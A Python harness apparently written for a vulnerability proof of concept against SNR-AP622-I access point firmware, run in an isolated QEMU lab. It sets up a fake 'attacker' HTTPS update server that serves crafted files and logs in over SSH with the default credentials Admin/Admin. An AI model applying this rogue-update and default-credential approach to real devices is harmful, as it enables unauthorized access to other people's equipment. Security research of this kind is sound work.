#!/usr/bin/env python3
"""Full-system QEMU driver for the SNR-AP622-I (B15-13) PoC.

Runs inside a private network namespace (unshare -Urn, loopback only):
  * a fake "attacker" HTTPS update server (self-signed certificate) on 127.0.0.1:8443,
  * one qemu-system-aarch64 VM: Debian 6.1.0-50-arm64 kernel + the unmodified vendor rootfs as
    initramfs (see build.sh), slirp with restrict=off so the guest can reach the fake server at
    10.0.2.2, and one hostfwd for the SSH default-credential test.
  * when the guest opens its SSH window, logs in as Admin/Admin from the host and records the output.
Terminates the VM on exit (no qemu process is left behind).
"""
import http.server, os, pathlib, re, socket, ssl, subprocess, sys, threading, time

W = pathlib.Path(sys.argv[1])
OUT = pathlib.Path(sys.argv[2])
OUT.mkdir(parents=True, exist_ok=True)
subprocess.run(['ip', 'link', 'set', 'lo', 'up'], check=True)

def free_port():
    s = socket.socket(); s.bind(('127.0.0.1', 0)); p = s.getsockname()[1]; s.close(); return p

ssh_port = free_port()
srv_log = (OUT / 'attacker_https.log').open('a')

class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory=str(W / 'craft'), **kw)
    def log_message(self, fmt, *args):
        srv_log.write('%s client=%s %s\n' % (time.strftime('%H:%M:%S'), self.client_address[0], fmt % args))
        srv_log.flush()
    def end_headers(self):
        self.send_header('Connection', 'close'); super().end_headers()

httpd = http.server.ThreadingHTTPServer(('127.0.0.1', 8443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(str(W / 'attacker.pem'), str(W / 'attacker.key'))
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
threading.Thread(target=httpd.serve_forever, daemon=True).start()

for p in ('console.log', 'guest.log'):
    (OUT / p).write_bytes(b'')
args = ['qemu-system-aarch64', '-name', 'B15-13-poc', '-accel', 'tcg', '-cpu', 'cortex-a53', '-smp', '2', '-m', '1024M',
        '-nodefaults', '-no-user-config', '-display', 'none', '-monitor', 'none', '-no-reboot', '-pidfile', str(OUT / 'vm.pid'),
        '-machine', 'virt,gic-version=2', '-dtb', str(W / 'board.dtb'), '-kernel', str(W / 'debian' / 'linux'),
        '-initrd', str(W / 'boot.cpio'),
        '-append', 'console=ttyAMA0,115200 rdinit=/init rootfstype=ramfs panic=0 loglevel=7 net.ifnames=0',
        '-serial', 'file:' + str(OUT / 'console.log'), '-serial', 'file:' + str(OUT / 'guest.log'),
        '-netdev', 'user,id=n0,ipv6=off,restrict=off,hostfwd=tcp:127.0.0.1:%d-10.0.2.15:22' % ssh_port,
        '-device', 'virtio-net-device,netdev=n0,mac=52:54:00:15:13:01']
(OUT / 'qemu.cmd').write_text(' \\\n  '.join(args) + '\n')
(OUT / 'ssh_port.txt').write_text('%d\n' % ssh_port)
qlog = (OUT / 'qemu.log').open('wb')
t0 = time.time()
(OUT / 'timing.txt').write_text(time.strftime('%Y-%m-%dT%H:%M:%S%z') + ' start\n')
vm = subprocess.Popen(args, stdout=qlog, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)

askpass = OUT / 'askpass.sh'
askpass.write_text('#!/bin/sh\necho Admin\n'); askpass.chmod(0o755)

def ssh_login():
    env = dict(os.environ, SSH_ASKPASS=str(askpass), SSH_ASKPASS_REQUIRE='force', DISPLAY=':0')
    cmd = ['setsid', '-w', 'ssh', '-F', '/dev/null', '-p', str(ssh_port), '-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=/dev/null',
           '-o', 'PubkeyAuthentication=no', '-o', 'PreferredAuthentications=password,keyboard-interactive',
           '-o', 'ConnectTimeout=15', '-o', 'LogLevel=ERROR', 'Admin@127.0.0.1',
           'id; echo LOGIN_SHELL=$0; head -3 /etc/openwrt_release; grep ^Admin /etc/passwd']
    (OUT / 'ssh_cmd.txt').write_text('SSH_ASKPASS=./askpass.sh SSH_ASKPASS_REQUIRE=force ' + ' '.join(cmd[2:]) + '\n')
    lines = ['$ SSH_ASKPASS=./askpass.sh SSH_ASKPASS_REQUIRE=force ' + ' '.join(cmd[2:])]
    try:
        r = subprocess.run(cmd, env=env, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=120)
        lines += [r.stdout.rstrip('\n'), 'ssh_exit=%d' % r.returncode] + ([r.stderr.rstrip('\n')] if r.stderr.strip() else [])
    except subprocess.TimeoutExpired:
        lines.append('ssh timeout')
    (OUT / 'ssh.txt').write_text('\n'.join(lines) + '\n')

def guest():
    return (OUT / 'guest.log').read_bytes().decode('latin1')

did_ssh = False
status = 'timeout'
try:
    while time.time() - t0 < 480:
        if vm.poll() is not None:
            status = 'vm-exited'; break
        g = guest()
        if 'Kernel panic' in (OUT / 'console.log').read_bytes().decode('latin1'):
            status = 'kernel-panic'; break
        if not did_ssh and '[lab] ssh window open' in g:
            time.sleep(2); ssh_login(); did_ssh = True
        if '[lab] done' in g:
            time.sleep(8); status = 'poc-done'; break
        time.sleep(1)
finally:
    if vm.poll() is None:
        vm.terminate()
        try: vm.wait(20)
        except subprocess.TimeoutExpired:
            vm.kill(); vm.wait()
    httpd.shutdown(); srv_log.close(); qlog.close()
    with (OUT / 'timing.txt').open('a') as f:
        f.write('%s end status=%s qemu_exit=%s elapsed=%.0fs\n' % (time.strftime('%Y-%m-%dT%H:%M:%S%z'), status, vm.returncode, time.time() - t0))
print('status:', status, 'qemu exit:', vm.returncode, 'elapsed: %.0fs' % (time.time() - t0))
